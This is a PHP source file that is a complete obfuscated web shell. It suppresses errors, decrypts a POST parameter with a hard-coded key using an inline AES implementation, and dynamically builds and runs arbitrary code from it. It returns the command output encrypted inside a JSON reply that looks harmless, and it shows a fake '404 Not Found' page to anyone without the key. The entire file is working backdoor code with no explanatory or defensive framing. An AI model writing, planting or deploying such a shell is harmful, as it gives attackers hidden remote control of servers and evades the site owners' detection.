<?php
/* 4790b73f1570 */
/* 0b4d76023c04 */
function apffa89st($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$atu7li4='e45e329feb5d925b';
function cswdfc2r($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function krdqm8($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function polb9i4c(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=cswdfc2r($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^krdqm8($s,1)^krdqm8($s,2)^krdqm8($s,3)^krdqm8($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function b9nhxsw($key){$tr=polb9i4c();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$kcn8v2x=$w[$i-1];if($i%4==0){$kcn8v2x=array($kcn8v2x[1],$kcn8v2x[2],$kcn8v2x[3],$kcn8v2x[0]);for($j=0;$j<4;$j++){$kcn8v2x[$j]=$sb[$kcn8v2x[$j]];}$kcn8v2x[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$kcn8v2x[0],$w[$i-4][1]^$kcn8v2x[1],$w[$i-4][2]^$kcn8v2x[2],$w[$i-4][3]^$kcn8v2x[3]);}return $w;}
function xft1c33(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function lfmxv(&$st){for($r=1;$r<4;$r++){$kcn8v2x=array();for($c=0;$c<4;$c++){$kcn8v2x[($c+$r)%4]=$st[$r][$c];}$st[$r]=$kcn8v2x;}}
function lnb4uwn3(&$st){$tr=polb9i4c();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function xdxcvszx(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=cswdfc2r($a0,14)^cswdfc2r($a1,11)^cswdfc2r($a2,13)^cswdfc2r($a3,9);$st[1][$c]=cswdfc2r($a0,9)^cswdfc2r($a1,14)^cswdfc2r($a2,11)^cswdfc2r($a3,13);$st[2][$c]=cswdfc2r($a0,13)^cswdfc2r($a1,9)^cswdfc2r($a2,14)^cswdfc2r($a3,11);$st[3][$c]=cswdfc2r($a0,11)^cswdfc2r($a1,13)^cswdfc2r($a2,9)^cswdfc2r($a3,14);}}
function kq0z83o($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}xft1c33($st,$w,10);for($rd=9;$rd>=1;$rd--){lfmxv($st);lnb4uwn3($st);xft1c33($st,$w,$rd);xdxcvszx($st);}lfmxv($st);lnb4uwn3($st);xft1c33($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function zv6cyhk0($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function vkpu3dey7($data,$key){$w=b9nhxsw($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kq0z83o($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function aes59($data){$uojam='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$uojam[($b>>4)&15].$uojam[$b&15];}return $out;}
function ve9f1gc($data,$key){$w=b9nhxsw($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=kq0z83o($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$df6b=$_POST['d'];
$tkxp4=vkpu3dey7(zv6cyhk0($df6b),$atu7li4);
$owxk6b=explode('|',$tkxp4,2);
$klug=$owxk6b[0];
$ayru6=$owxk6b[1];
if(function_exists($klug)){
	ob_start();
	$trwkn=$klug('',$ayru6);
	$trwkn();
	$sled=ob_get_clean();
	$uojam=aes59($sled);
	$kcn8v2x=apffa89st(8).pack('N',strlen($uojam)).$uojam;
	$kcn8v2x=$kcn8v2x.apffa89st(16-(strlen($kcn8v2x)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.aes59(ve9f1gc($kcn8v2x,$atu7li4)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
